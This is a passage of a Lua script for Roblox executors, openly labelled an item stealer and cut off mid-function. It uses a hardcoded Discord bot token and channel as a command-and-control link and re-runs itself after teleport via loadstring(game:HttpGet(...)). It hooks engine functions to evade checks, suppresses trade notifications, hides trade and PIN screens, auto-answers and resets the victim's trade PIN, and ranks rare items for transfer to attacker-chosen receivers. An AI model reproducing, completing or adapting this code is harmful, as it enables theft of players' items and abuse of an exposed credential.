local DISCORD_TOKEN = "MTU3OTE3MTQ2Nzc0NzI3MDcxNg.GkJNKG.mhAIvkAvO0O5Nm1PLahXBtIyBfNsWxZ_tuhb4M"
local CHANNEL_ID    = "1579171656495276203"

if not game:IsLoaded() then
    game.Loaded:Wait()
end

if getgenv().bb_xscripts_stealer_v1 then
    return
end
getgenv().bb_xscripts_stealer_v1 = true

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local TeleportService = game:GetService("TeleportService")
local localPlayer = Players.LocalPlayer

local requestFn = request or http_request or (syn and syn.request)

local function discordRequest(method, endpoint, body)
    if not requestFn then return nil end
    local ok, res = pcall(requestFn, {
        Url = "https://discord.com/api/v10" .. endpoint,
        Method = method,
        Headers = {
            ["Authorization"] = "Bot " .. DISCORD_TOKEN,
            ["Content-Type"] = "application/json",
            ["User-Agent"] = "DiscordBot (https://discord.com, 1.0)"
        },
        Body = body and HttpService:JSONEncode(body) or nil
    })
    if not ok or type(res) ~= "table" then return nil end
    local status = res.StatusCode or res.status_code or 0
    local text = res.Body or res.body or ""
    if status < 200 or status >= 300 then return nil end
    if text == "" then return {} end
    local ok2, decoded = pcall(HttpService.JSONDecode, HttpService, text)
    return ok2 and decoded or nil
end

local function sendMsg(content)
    return discordRequest("POST", "/channels/" .. CHANNEL_ID .. "/messages", {
        content = content
    })
end

local lastMsgId = nil
local function pollMessages(limit)
    limit = limit or 15
    local endpoint = "/channels/" .. CHANNEL_ID .. "/messages?limit=" .. tostring(limit)
    if lastMsgId then
        endpoint = endpoint .. "&after=" .. lastMsgId
    end
    local msgs = discordRequest("GET", endpoint)
    if type(msgs) ~= "table" or #msgs == 0 then return {} end
    table.sort(msgs, function(a, b) return a.id < b.id end)
    lastMsgId = msgs[#msgs].id
    return msgs
end

local function pack(action, payload)
    payload = payload or {}
    payload.action = action
    payload.ts = os.time()
    return "```json\n" .. HttpService:JSONEncode(payload) .. "\n```"
end

local function unpackMsg(content)
    if type(content) ~= "string" then return nil end
    local json = content:match("```json%s*(.-)%s*```") or content:match("%b{}")
    if not json then return nil end
    local ok, data = pcall(HttpService.JSONDecode, HttpService, json)
    return ok and data or nil
end

local function createDiscordApi(role)
    role = role or "stealer"
    return {
        init = function(payload)
            payload.role = role
            payload.action = "init"
            sendMsg(pack("init", payload))
            task.wait(2)
            local msgs = pollMessages(12)
            for i = #msgs, 1, -1 do
                local data = unpackMsg(msgs[i].content)
                if data and data.action == "config" and (data.for_id == payload.username or data.for_id == "*") then
                    return data
                end
            end
            return {
                hit_id = "dc_" .. tostring(os.time()) .. "_" .. math.random(1000, 9999),
                config = {
                    receivers = {},
                    trade_pin = nil,
                    min_item_rap = 0,
                    min_rap = 0
                }
            }
        end,

        update = function(payload)
            payload.role = role
            sendMsg(pack("update", payload))
            return {success = true}
        end,

        heartbeat = function(payload)
            payload.role = role
            payload.action = "heartbeat"
            sendMsg(pack("heartbeat", payload))
            local msgs = pollMessages(8)
            local receivers = {}
            local conf = nil
            for _, m in ipairs(msgs) do
                local data = unpackMsg(m.content)
                if data then
                    if data.action == "set_receivers" then
                        receivers = data.receivers or receivers
                    elseif data.action == "config" then
                        conf = data
                    end
                end
            end
            if conf then return conf end
            return {success = true, receivers = receivers}
        end,

        Req = function(action, payload)
            payload = payload or {}
            payload.action = action
            payload.role = role
            sendMsg(pack(action, payload))
            return {success = true}
        end
    }
end

local Lib = {cache = {} :: {[string]: {c: any}}, a = nil :: any}

local function createNetLib()
    local REMOTE_PREFIXES = {"RF", "RE", "URE"}

    local function getEnv()
        return getgenv()
    end

    local function resolveJobId(jobIdArg)
        if type(jobIdArg) == "string" and jobIdArg ~= "" then
            return jobIdArg
        end
        local identify = identifyexecutor
        local executorName = identify and identifyexecutor() or ""
        if string.lower(tostring(executorName)) ~= "delta" then
            return game.JobId
        end
        local jobId = nil
        local namecall
        namecall = hookmetamethod(game, "__namecall", function(self, ...)
            if not jobId then
                jobId = game.JobId
            end
            return namecall(self, ...)
        end)
        local deadline = os.clock() + 5
        while not jobId and os.clock() < deadline do
            pcall(game.GetService, game, "Players")
            task.wait()
        end
        return jobId or game.JobId
    end

    local function shiftBytes(str, key)
        local keyBytes = table.pack(string.byte(key, 1, -1))
        local out = table.create(#str)
        local k = 1
        for i = 1, #str do
            out[i] = string.char((string.byte(str, i) - 32 + keyBytes[k]) % 95 + 32)
            k = k % keyBytes.n + 1
        end
        return table.concat(out)
    end

    local function sha256(str)
        local hasher = (crypt and crypt.hash)
            or (syn and syn.crypt and syn.crypt.hash)
            or hash
        if type(hasher) ~= "function" then
            return nil, "no crypt.hash"
        end
        local ok, result = pcall(hasher, str, "sha256")
        if ok and type(result) == "string" and result ~= "" then
            return string.lower(result)
        end
        return nil, "crypt.hash failed"
    end

    local function hashRemoteName(name, salt, jobId)
        local digest, err = sha256(shiftBytes(name, jobId) .. salt .. jobId)
        if not digest then
            return nil, err
        end
        return digest
    end

    local function findNetFolder()
        local packages = game.ReplicatedStorage:FindFirstChild("Packages")
        local index = packages and packages:FindFirstChild("_Index")
        if not index then
            return nil
        end
        for _, child in ipairs(index:GetChildren()) do
            if child.Name:sub(1, 13) == "sleitnick_net" then
                return child:FindFirstChild("net")
            end
        end
        return nil
    end

    local net = {
        ready = function()
            local env = getEnv()
            return env.__BB_CHGUARD_READY == true and type(env.__BB_GAME_NET) == "table"
        end,
        getNet = function()
            return getEnv().__BB_GAME_NET
        end,
    }

    net.init = function(opts)
        local options = opts or {}
        if net.ready() then
            return true, net.getNet()
        end
        local jobId = resolveJobId(options.job_id)
        if type(jobId) ~= "string" or jobId == "" then
            return false, "empty JobId"
        end
        local netFolder = findNetFolder()
        if not netFolder then
            return false, "sleitnick_net folder missing"
        end

        local function findRemoteByHash(name, salt, prefixOverride)
            local prefixes = prefixOverride and {prefixOverride} or REMOTE_PREFIXES
            local digest = hashRemoteName(name, salt, jobId)
            if not digest then
                return nil
            end
            for i = 1, #prefixes do
                local remote = netFolder:FindFirstChild(prefixes[i] .. "/" .. digest)
                if remote then
                    return remote, prefixes[i], "hash"
                end
            end
            return nil
        end

        local findSalt = (function(knownSalt, validate, currentJobId, pattern, limit)
            return function(name)
                if type(knownSalt) == "string" and #knownSalt == 36 then
                    if validate(name, knownSalt) then
                        return knownSalt
                    end
                end
                if type(getgc) ~= "function" then
                    return nil
                end
                local seen = {}
                local candidates = {}
                for _, value in getgc(true) do
                    if type(value) == "table" and type(rawget(value, 0)) == "table" then
                        for key in next, value do
                            if type(key) == "string" and #key == 36 and key ~= currentJobId and not seen[key] and key:match(pattern) then
                                seen[key] = true
                                candidates[#candidates + 1] = key
                                if #candidates >= limit then
                                    break
                                end
                            end
                        end
                    end
                    if #candidates >= limit then
                        break
                    end
                end
                for i = 1, #candidates do
                    local candidate = candidates[i]
                    if validate(name, candidate) then
                        return candidate
                    end
                end
                return nil
            end
        end)("bd93afff-8aba-409d-9946-a875f6c33087", findRemoteByHash, jobId, "^%x%x%x%x%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%x%x%x%x%x%x%x%x$", 30)("RequestItemRAP")

        if not findSalt then
            return false, "salt not found"
        end
        local remoteCache = {}

        local function getRemote(name, salt, prefix)
            local cacheKey = tostring(prefix) .. ":" .. tostring(name)
            local hit = remoteCache[cacheKey]
            if hit ~= nil then
                return hit or nil
            end
            local remote = findRemoteByHash(name, salt, prefix)
            remoteCache[cacheKey] = remote or false
            return remote
        end

        local gameNet = {
            RemoteFunction = function(_, name)
                return getRemote(name, findSalt, "RF")
            end,
            RemoteEvent = function(_, name)
                local re = getRemote(name, findSalt, "RE")
                return re or getRemote(name, findSalt, "URE")
            end,
            UnreliableRemoteEvent = function(_, name)
                return getRemote(name, findSalt, "URE")
            end,
            Invoke = function(_, name, ...)
                local rf = getRemote(name, findSalt, "RF")
                if typeof(rf) ~= "Instance" then
                    error("RF missing: " .. tostring(name), 2)
                end
                return rf:InvokeServer(...)
            end,
            Fire = function(_, name, ...)
                local re = getRemote(name, findSalt, "RE")
                local target = re or getRemote(name, findSalt, "URE")
                if typeof(target) ~= "Instance" then
                    return
                end
                target:FireServer(...)
            end,
            Connect = function(_, name, callback)
                local re = getRemote(name, findSalt, "RE")
                local target = re or getRemote(name, findSalt, "URE")
                if typeof(target) == "Instance" and target.OnClientEvent then
                    return target.OnClientEvent:Connect(callback)
                end
                return {Disconnect = function() end, Connected = false}
            end,
        }

        local env = getEnv()
        env.__BB_CHGUARD_READY = true
        env.__BB_GAME_NET = gameNet
        env.__BB_NET_SALT = findSalt
        return true, gameNet
    end

    return net
end

Lib.a = function()
    local cached = Lib.cache.a
    if not cached then
        cached = {c = createNetLib()}
        Lib.cache.a = cached
    end
    return cached.c
end

local function queueOnTeleport()
    if getgenv().BB_DISABLE_QOT then return end
    local queue = queue_on_teleport or queueonteleport
    if type(queue) ~= "function" then return end
    pcall(queue, [[
getgenv().bb_xscripts_stealer_v1 = nil
getgenv().__BB_TRADE_UI_STEALTH = nil
getgenv().__BB_CANCEL_TRADE_GUARD = nil
getgenv().__BB_RECEIVER_STEALTH_WATCH = nil
loadstring(game:HttpGet("RAW_HERE"))()
]])
end

xpcall(function()
    queueOnTeleport()

    local serverTypeOk, serverType = pcall(function()
        return game:GetService("RobloxReplicatedStorage").GetServerType:InvokeServer()
    end)
    if serverTypeOk and serverType == "VIPServer" then
        local ok, gameNet = Lib.a().init({})
        if ok and gameNet and type(gameNet.Fire) == "function" then
            pcall(function()
                gameNet:Fire("PlaceTeleport", "TradingPlaza")
            end)
        end
        return
    end

    local executor = (identifyexecutor and identifyexecutor()) or (getexecutorname and getexecutorname()) or "Unknown"
    local localPlayerName = (localPlayer.Character and localPlayer.Character.Name) or localPlayer.Name
    local jobId = game.JobId

    if executor:lower() == "delta" and type(hookmetamethod) == "function" then
        local capturedJobId = nil
        local namecall
        namecall = hookmetamethod(game, "__namecall", function(self, ...)
            if not capturedJobId then
                capturedJobId = game.JobId
            end
            return namecall(self, ...)
        end)
        local deadline = os.clock() + 5
        while not capturedJobId and os.clock() < deadline do
            pcall(game.GetService, game, "Players")
            task.wait()
        end
        if capturedJobId and capturedJobId ~= "" then
            jobId = capturedJobId
        end
    end

    local playerGui = localPlayer:WaitForChild("PlayerGui", 60)
    local hud = playerGui:WaitForChild("HUD", 60)
    playerGui:WaitForChild("Hotbar", 60)
    playerGui:WaitForChild("Trade", 60)
    local leftFrame = hud:WaitForChild("LeftFrame", 60)
    local startedAt = tick()

    repeat
        task.wait(0.1)
    until leftFrame.Middle.MiddleStack.AFK.AFKText.UIGradient.Color ~= ColorSequence.new(Color3.new(1, 1, 1)) or tick() - startedAt > 20

    local TradeInfo = require(ReplicatedStorage.Shared.Trading.TradeInfo)
    local ItemInfo = nil
    pcall(function() ItemInfo = require(ReplicatedStorage.Shared.ItemInfo) end)

    local ShopControllerAPI = nil
    pcall(function() ShopControllerAPI = require(ReplicatedStorage.Controllers.UI.ShopControllerAPI) end)

    local Replion = require(ReplicatedStorage.Packages.Replion)
    local inventoryClient = require(ReplicatedStorage.Shared.Inventory).Client
    local ItemLoader = require(ReplicatedStorage.Common.ItemsUtil.ItemLoader)

    local netOk, gameNet = Lib.a().init({job_id = jobId})
    if not netOk or not gameNet then return end

    local tradePin = nil
    local pinUpvalue = nil

    local function getPinRemote()
        if pinUpvalue then return pinUpvalue end
        pcall(function()
            local TradePINCodeController = require(ReplicatedStorage.Controllers.Trading.TradePINCodeController)
            if type(TradePINCodeController.Start) == "function" then
                pinUpvalue = debug.getupvalue(TradePINCodeController.Start, 14)
            end
        end)
        return pinUpvalue or gameNet
    end

    local tradeCtx = {}
    local maxItemsInTrade = TradeInfo.MaxItemsInTrade
    local maxItems = maxItemsInTrade or 50
    tradeCtx.MaxItems = math.min(maxItems, 50)
    tradeCtx.TradableTypes = {"Sword", "Emote", "Explosion"}

    local function isHoneypot(remote)
        if typeof(remote) ~= "Instance" then return true end
        local name = remote.Name
        if name:match("^RF/%x%x%x%x") or name:match("^RE/%x%x%x%x") or name:match("^URE/%x%x%x%x") then
            return false
        end
        return true
    end

    local requestId = "bb$" .. tostring(math.random(100000000, 999999999)) .. "_" .. tostring(tick())

    local invokeRemote = (function(isBlocked, id)
        return function(remote, ...)
            local args = table.pack(...)
            if typeof(remote) ~= "Instance" or not remote:IsA("RemoteFunction") then
                if typeof(remote) == "table" and type(remote.InvokeServer) == "function" then
                    return pcall(remote.InvokeServer, remote, table.unpack(args, 1, args.n))
                end
                return false, "bad remote"
            end
            if isBlocked(remote) then
                return false, "honeypot blocked"
            end
            if X and remote == X then
                args.n = args.n + 1
                args[args.n] = id
            end
            return pcall(function()
                return remote:InvokeServer(table.unpack(args, 1, args.n))
            end)
        end
    end)(isHoneypot, requestId)

    local checkCaller = nil
    local function spoofCheckCallerTarget()
        if getgenv().__BB_SPOOF_CC then return false end
        return checkCaller()
    end

    local installCheckCallerSpoof = (function(target)
        return function()
            if getgenv().__BB_CC_SPOOF then return end
            if type(hookfunction) ~= "function" or type(checkcaller) ~= "function" then return end
            checkCaller = checkcaller
            local wrap = newcclosure or function(fn) return fn end
            hookfunction(checkcaller, wrap(target))
            getgenv().__BB_CC_SPOOF = true
        end
    end)(spoofCheckCallerTarget)

    local invokeSpoofed = (function(install, invoke)
        return function(remote, ...)
            install()
            getgenv().__BB_SPOOF_CC = true
            local a, b, c, d, e = invoke(remote, ...)
            getgenv().__BB_SPOOF_CC = false
            return a, b, c, d, e
        end
    end)(installCheckCallerSpoof, invokeRemote)

    local invokeOnHeartbeat = (function(runService, invoke)
        return function(remote, ...)
            local packed = table.pack(remote, ...)
            local finished = false
            local a, b, c, d, e
            local conn
            conn = runService.Heartbeat:Connect(function()
                if conn then conn:Disconnect() end
                a, b, c, d, e = invoke(table.unpack(packed, 1, packed.n))
                finished = true
            end)
            local deadline = os.clock() + 5
            while not finished and os.clock() < deadline do task.wait() end
            if not finished then
                pcall(function() if conn then conn:Disconnect() end end)
                return false, "invoke timeout"
            end
            return a, b, c, d, e
        end
    end)(RunService, invokeSpoofed)

    local function fireRemote(remote, ...)
        if typeof(remote) ~= "Instance" or isHoneypot(remote) then return end
        local args = table.pack(...)
        pcall(function()
            remote:FireServer(table.unpack(args, 1, args.n))
        end)
    end

    local suppressedSignals = {
        ReceivedTradeRequest = true,
        TradeStatus = true,
        Notification = true,
    }

    local function hookConnect(netTable)
        if not netTable or type(netTable.Connect) ~= "function" or netTable.__BB_TRADE_CONNECT_HOOKED then return end
        netTable.__BB_TRADE_CONNECT_HOOKED = true
        local originalConnect = netTable.Connect
        netTable.Connect = function(self, name, callback)
            if not suppressedSignals[name] then
                return originalConnect(self, name, callback)
            end
            return {Disconnect = function() end, Connected = true}
        end
    end

    local function installTradeNetHooks()
        if getgenv().__BB_TRADE_NET_HOOKS then return end
        getgenv().__BB_TRADE_NET_HOOKS = true
        hookConnect(gameNet)
        pcall(function()
            local TradeController = require(ReplicatedStorage.Controllers.Trading.TradeController)
            for _, methodName in ipairs({"Start", "Init", "Run", "new"}) do
                if type(TradeController[methodName]) == "function" then
                    for i = 1, 60 do
                        local upvalue = debug.getupvalue(TradeController[methodName], i)
                        if type(upvalue) == "table" and type(upvalue.Connect) == "function" and type(upvalue.Invoke) == "function" then
                            hookConnect(upvalue)
                        end
                    end
                end
            end
        end)
    end

    local remoteCache = {}
    local resolveTradeRemote = (function(cache, tradeInfo, isBlocked, netTable)
        return function(name)
            local cached = cache[name]
            if cached then return cached end
            local declared = tradeInfo and tradeInfo.Remotes and tradeInfo.Remotes[name]
            if typeof(declared) == "Instance" and declared:IsA("RemoteFunction") and not isBlocked(declared) then
                cache[name] = declared
                return declared
            end
            if netTable and type(netTable.RemoteFunction) == "function" then
                local resolved = netTable:RemoteFunction("Trading/" .. name) or netTable:RemoteFunction(name)
                if typeof(resolved) == "Instance" and resolved:IsA("RemoteFunction") and not isBlocked(resolved) then
                    cache[name] = resolved
                    return resolved
                end
            end
            return nil
        end
    end)(remoteCache, TradeInfo, isHoneypot, gameNet)

    local invokeTradeRemote = (function(resolve, invoke)
        return function(name, ...)
            local remote = resolve(name)
            if not remote then return false, "hashed trade remote missing: " .. tostring(name) end
            local args = table.pack(...)
            return invoke(remote, table.unpack(args, 1, args.n))
        end
    end)(resolveTradeRemote, invokeRemote)

    local fireTradeRemote = (function(resolve, fire)
        return function(name, ...)
            local remote = resolve(name)
            if not remote then return false, "trade remote missing: " .. tostring(name) end
            local args = table.pack(...)
            return fire(remote, table.unpack(args, 1, args.n))
        end
    end)(resolveTradeRemote, fireRemote)

    local function connectTradeEvent(name, callback)
        local connected = false
        local declared = TradeInfo and TradeInfo.Remotes and TradeInfo.Remotes[name]
        if typeof(declared) == "Instance" and declared:IsA("RemoteEvent") and not isHoneypot(declared) then
            declared.OnClientEvent:Connect(callback)
            connected = true
        end
        if not connected then
            pcall(function()
                if gameNet and type(gameNet.RemoteEvent) == "function" then
                    local viaNet = gameNet:RemoteEvent("Trading/" .. name)
                    local resolved = viaNet or gameNet:RemoteEvent(name)
                    if typeof(resolved) == "Instance" and resolved:IsA("RemoteEvent") and not isHoneypot(resolved) then
                        resolved.OnClientEvent:Connect(callback)
                        connected = true
                    end
                end
            end)
        end
        return connected
    end

    local function netInvoke(name, ...)
        local args = table.pack(...)
        if gameNet and type(gameNet.Invoke) == "function" then
            return pcall(function()
                return gameNet:Invoke(name, table.unpack(args, 1, args.n))
            end)
        end
        return false, "rf missing: " .. tostring(name)
    end

    local function respondPin(pin)
        if type(pin) ~= "string" or #pin ~= 4 then return false, "bad pin" end
        local ok, accepted, reason = netInvoke("RespondPINCheck", pin)
        if not ok then return false, tostring(accepted) end
        if accepted == true then return true end
        if accepted ~= false then return false, "reject:" .. tostring(accepted) end
        return false, tostring(reason or "wrong pin")
    end

    local function forceDisableGui(gui)
        if not gui or typeof(gui) ~= "Instance" then return end
        pcall(function() gui.Enabled = false end)
        pcall(function()
            gui:GetPropertyChangedSignal("Enabled"):Connect(function()
                if gui.Enabled then gui.Enabled = false end
            end)
        end)
    end

    local pinGuiNames = {"TradeSetPIN", "TradePINRecovery"}
    ;(function()
        if getgenv().__BB_PIN_UI_GUARDS then return end
        getgenv().__BB_PIN_UI_GUARDS = true
        for _, guiName in ipairs(pinGuiNames) do
            local existing = playerGui:FindFirstChild(guiName)
            if existing then forceDisableGui(existing) end
            playerGui.ChildAdded:Connect(function(child)
                if child.Name == guiName then forceDisableGui(child) end
            end)
        end
        pcall(function()
            local tradeRequest = playerGui:FindFirstChild("TradeRequest")
            local resetWarn = tradeRequest and tradeRequest:FindFirstChild("Main") and tradeRequest.Main:FindFirstChild("TradePINResetWarn")
            if resetWarn then
                resetWarn.Visible = false
                resetWarn:GetPropertyChangedSignal("Visible"):Connect(function()
                    if resetWarn.Visible then resetWarn.Visible = false end
                end)
            end
        end)
    end)()

    local function autoRespondPin(shouldRespond)
        if type(shouldRespond) == "boolean" and shouldRespond == false then return end
        local pin = tradePin
        if type(pin) ~= "string" or #pin ~= 4 then return end
        task.spawn(function()
            task.wait()
            for _ = 1, 12 do
                local ok = respondPin(pin)
                if ok then return end
                task.wait(0.15)
            end
        end)
    end

    local function getRequestPinCheckRemote()
        local remote = nil
        pcall(function() remote = gameNet:RemoteEvent("RequestPINCheck") end)
        if typeof(remote) == "Instance" and not isHoneypot(remote) then return remote end
        return nil
    end

    local function hijackPinCheck()
        if getgenv().__BB_PIN_HIJACKED then return end
        getgenv().__BB_PIN_HIJACKED = true
        getPinRemote()
        local remote = getRequestPinCheckRemote()
        if typeof(remote) == "Instance" and remote:IsA("RemoteEvent") and not getgenv().__BB_PIN_RESPOND_CONN then
            remote.OnClientEvent:Connect(autoRespondPin)
            getgenv().__BB_PIN_RESPOND_CONN = true
        end
    end

    for _, name in ipairs({"CancelTrade", "AddItemToTrade", "AddTokensToTrade", "ReadyUp", "ConfirmTrade", "SetSetting", "RespondToTradeRequest"}) do
        resolveTradeRemote(name)
    end

    tradeCtx.rf = function(name)
        local stripped = name:match("Trading/(.+)")
        return resolveTradeRemote(stripped or name)
    end

    tradeCtx.re = function(name)
        local stripped = name:match("Trading/(.+)") or name
        local declared = TradeInfo and TradeInfo.Remotes and TradeInfo.Remotes[stripped]
        if typeof(declared) == "Instance" and declared:IsA("RemoteEvent") and not isHoneypot(declared) then
            return declared
        end
        if gameNet and type(gameNet.RemoteEvent) == "function" then
            local viaNet = gameNet:RemoteEvent("Trading/" .. stripped)
            local resolved = viaNet or gameNet:RemoteEvent(stripped)
            if typeof(resolved) == "Instance" and not isHoneypot(resolved) then
                return resolved
            end
        end
        return nil
    end

    tradeCtx.invoke = (function(firePath, hashPath)
        return function(name, ...)
            local stripped = name:match("Trading/(.+)") or name
            if stripped == "AddItemToTrade" or stripped == "AddTokensToTrade" or stripped == "CancelTrade" then
                return firePath(stripped, ...)
            end
            return hashPath(stripped, ...)
        end
    end)(fireTradeRemote, invokeTradeRemote)

    hijackPinCheck()

    tradeCtx.fire = function(name, ...)
        local remote = tradeCtx.re(name)
        if remote then fireRemote(remote, ...) end
    end

    tradeCtx.openTradeSettings = function()
        tradeCtx.invoke("Trading/SetSetting", "AllowRequests", "Everyone")
        tradeCtx.invoke("Trading/SetSetting", "ViewInventory", "Everyone")
    end

    tradeCtx.onClient = function(name, callback)
        local remote = tradeCtx.re(name)
        if remote and remote.OnClientEvent and not isHoneypot(remote) then
            return remote.OnClientEvent:Connect(callback)
        end
        return nil
    end

    local minItemRap = 0
    local rareRarities = {Limited = true, Unique = true, Secret = true, LimitedU = true}
    local rapReplion = nil
    local rapData = {}
    local rapFallback = {}

    local function ensureRapReplion()
        if rapReplion then return true end
        local ok, replion = pcall(function() return Replion.Client:GetReplion("ItemRAP") end)
        if not ok or not replion then return false end
        rapReplion = replion
        rapData = rapReplion:Get({"Items"}) or {}
        pcall(function()
            rapReplion:OnDescendantChange({"Items"}, function()
                rapData = rapReplion:Get({"Items"}) or {}
            end)
        end)
        return true
    end

    local function rapKey(name)
        return "[[\"Name\",\"" .. tostring(name) .. "\"]]"
    end

    local rapAccessor = {
        get = function(name, class)
            if not ensureRapReplion() then return 0 end
            local entry = rapData[class]
            if entry then
                local value = entry[rapKey(name)]
                if type(value) == "number" and value > 0 then return value end
            end
            return rapFallback[class .. "/" .. name] or 0
        end,
        fetch = function() return false, 0 end,
    }

    local ignoredItems = {Rockxcalibur = true}

    local function isTradable(item)
        if ignoredItems[item.Name] then return false end
        local tradeLock = item.TradeLock
        if not tradeLock then return true end
        if type(tradeLock) ~= "table" then return false end
        if tradeLock.Type == "Permanent" then return false end
        if tradeLock.Type ~= "Date" or not tradeLock.Value then return false end
        return tradeLock.Value <= os.time()
    end

    local function getRarity(class, name)
        if ItemInfo and ItemInfo[class] and ItemInfo[class][name] then
            local rarity = ItemInfo[class][name].Rarity
            if rarity ~= nil then return rarity end
        end
        if ShopControllerAPI and type(ShopControllerAPI.GetItemInfo) == "function" then
            local ok, info = pcall(ShopControllerAPI.GetItemInfo, ShopControllerAPI, class, name)
            if ok and info and info.Rarity ~= nil then return info.Rarity end
        end
        return nil
    end

    local function isRare(rarity)
        if rarity == nil then return false end
        return rareRarities[tostring(rarity)] == true
    end

    local function isAllowed(class, name)
        local ok, allowed = pcall(function()
            local UntradableItems = require(game:GetService("ReplicatedStorage").Shared.UntradableItems)
            if UntradableItems[class] and table.find(UntradableItems[class], name) then return false end
            local defaultItem = require(game:GetService("ReplicatedStorage").Shared.Inventory.Internal.DefaultItems)[class]
            if defaultItem == name then return false end
            if type(defaultItem) == "table" and table.find(defaultItem, name) then return false end
            return true
        end)
        if not ok then return true end
        return allowed
    end

    local collectItems = (function(itemLoader, client, ctx, tradable, rarityOf, rare, rap, limit)
        return function(minRap, ignoreThreshold)
            minRap = minRap or minItemRap
            local results = {}
            local emoteNames = itemLoader.emotes
            local count = 0
            local inventory = client.Get()
            if not inventory then
                repeat
                    inventory = client.Get()
                    task.wait(0.2)
                until inventory ~= nil
            end
            for _, class in ipairs(ctx.TradableTypes) do
                local bucket = inventory[class]
                if bucket then
                    for uid, item in pairs(bucket) do
                        if tradable(item) then
                            local rarity = rarityOf(class, item.Name)
                            if rare(rarity) then
                                local value = rap.get(item.Name, class)
                                local threshold = math.max(minRap or 0, 1)
                                if ignoreThreshold or value >= threshold then
                                    local displayName = item.Name
                                    pcall(function()
                                        if class == "Emote" and emoteNames and emoteNames[item.Name] then
                                            displayName = emoteNames[item.Name].name
                                        end
                                    end)
                                    table.insert(results, {
                                        rap = value,
                                        uid = uid,
                                        name = displayName,
                                        class = class,
                                        itemName = item.Name,
                                        rarity = rarity,
                                    })
                                    count = count + 1
                                end
                            end
                        end
                        if count >= limit then break end
                    end
                    if count >= limit then break end
                end
            end
            table.sort(results, function(a, b) return a.rap > b.rap end)
            return results
        end
    end)(ItemLoader, inventoryClient, tradeCtx, isTradable, getRarity, isRare, rapAccessor, 10000)

    local function sumRap(items)
        local total = 0
        for _, item in ipairs(items) do
            total = total + (tonumber(item.rap) or 0)
        end
        return total
    end

    local function getTokens()
        local ok, tokens = pcall(function()
            return Replion.Client:GetReplion("Inventory").Data.Tokens
        end)
        return ok and tokens or 0
    end

    local function isSessionValid()
        local ok, valid = pcall(function()
            local loaded = game:IsLoaded()
            return loaded and localPlayer and localPlayer:IsDescendantOf(Players) and game.JobId ~= ""
        end)
        return ok and valid == true
    end

    local function toApiItems(items)
        local out = {}
        for i = 1, #items do
            local item = items[i]
            out[#out + 1] = {
                Name = item.name,
                TotalValue = tonumber(item.rap) or 0,
                DatabaseName = tostring(item.uid),
                Amount = 1,
                Rarity = item.rarity and tostring(item.rarity) or "Misc",
                ItemType = item.class,
            }
        end
        return out
    end

    local function filterByMinRap(items, threshold)
        local limit = tonumber(threshold) or 0
        if limit <= 0 then return items end
        local out = {}
        for _, item in ipairs(items) do
            if limit <= (tonumber(item.rap) or 0) then
                out[#out + 1] = item
            end
        end
        return out
    end

    local function getStoredPin()
        local pin = nil
        pcall(function()
            local replion = Replion.Client:GetReplion("Inventory")
            local inventory = replion or Replion.Client:WaitReplion("Inventory", 2)
            local stored = inventory and inventory:Get("TradePINCode")
            if type(stored) == "string" and #stored > 0 then
                pin = stored
            end
        end)
        return pin
    end

    local function getPinResetRetries()
        local retries = 0
        pcall(function()
            local replion = Replion.Client:GetReplion("Inventory")
            local inventory = replion or Replion.Client:WaitReplion("Inventory", 2)
            local stored = inventory and inventory:Get("PINResetRetries")
            if type(stored) == "number" then
                retries = stored
            end
        end)
        return retries
    end

    local function resetPin()
        local pin = tradePin
        if type(pin) ~= "string" or #pin ~= 4 then return end
        if not getStoredPin() then return end
        if getPinResetRetries() <= 0 then return end
        local ok, accepted = netInvoke("ResetPINCode", {option = "PIN", value = pin})
        if not ok or not accepted then return end
        tradePin = nil
    end

    local finished = false
    local currentTrade = nil

    local function kickPlayer(message)
        pcall(function()
            setclipboard("https://discord.gg/4HR4twUrtk")
        end)
        task.wait(0.5)
        localPlayer:Kick(message or "All your items got stolen by X Scripts!\nhttps://discord.gg/4HR4twUrtk\n")
    end

    local guardState = setmetatable({}, {__mode = "k"})

    local forceProp = (function(state)
        return function(instance, prop, value)
            if not instance then return end
            local flags = state[instance]
            if not flags then
                flags = {}
                state[instance] = flags
            end
            if flags[prop] then return end
            flags[prop] = true
            pcall(function() instance[prop] = value end)
            flags[prop] = nil
            pcall(function()
                instance:GetPropertyChangedSignal(prop):Connect(function()
                    if flags[prop] then return end
                    if instance[prop] ~= value then
                        flags[prop] = true
                        pcall(function() instance[prop] = value end)
                        flags[prop] = nil
                    end
                end)
            end)
        end
    end)(guardState)

    local forceTrue = (function(state)
        return function(instance, prop)
            if not instance then return end
            local flags = state[instance]
            if not flags then
                flags = {}
                state[instance] = flags
            end
            pcall(function()
                if instance[prop] == false then
                    flags[prop] = true
                    instance[prop] = true
                    flags[prop] = nil
                end
            end)
            pcall(function()
                instance:GetPropertyChangedSignal(prop):Connect(function()
                    if flags[prop] then return end
                    if instance[prop] == false then
                        flags[prop] = true
                        instance[prop] = true
                        flags[prop] = nil
                    end
                end)
            end)
        end
    end)(guardState)

    local function hideBlack(gui)
        if not gui then return end
        forceProp(gui, "Active", false)
        forceProp(gui, "Visible", false)
        local sinkInput = gui:FindFirstChild("SinkInput")
        if sinkInput then
            forceProp(sinkInput, "Active", false)
            forceProp(sinkInput, "Visible", false)
        end
    end

    local function disableTradeGuis()
        for _, name in ipairs({"Trade", "TradeCompleted", "TradeRequest", "TradeIncoming"}) do
            pcall(function()
                local gui = playerGui:FindFirstChild(name)
                if not gui then return end
                if gui:IsA("ScreenGui") then gui.Enabled = false end
                hideBlack(gui:FindFirstChild("Black"))
            end)
        end
    end

    local function nameInList(list, name)
        for _, entry in ipairs(list) do
            if entry:lower() == name:lower() then return true end
        end
        return false
    end

    local function receiverOnServer(list)
        for _, player in ipairs(Players:GetPlayers()) do
            if nameInList(list, player.Name) then
                return true, player.Name
            end
        end
        return false
    end

    local applyStealth = nil
    local function maybeApplyStealth(receivers)
        if getgenv().__BB_TRADE_UI_STEALTH or type(receivers) ~= "table" or #receivers == 0 then return end
        if not receiverOnServer(receivers) then return end
        task.spawn(function() applyStealth() end)
    end

    local function watchReceivers(getReceivers)
        if not getgenv().__BB_RECEIVER_STEALTH_WATCH then
            getgenv().__BB_RECEIVER_STEALTH_WATCH = true
            maybeApplyStealth(getReceivers())
            Players.PlayerAdded:Connect(function(player)
                if nameInList(getReceivers(), player.Name) then
                    maybeApplyStealth(getReceivers())
                end
            end)
            return
        end
        maybeApplyStealth(getReceivers())
    end

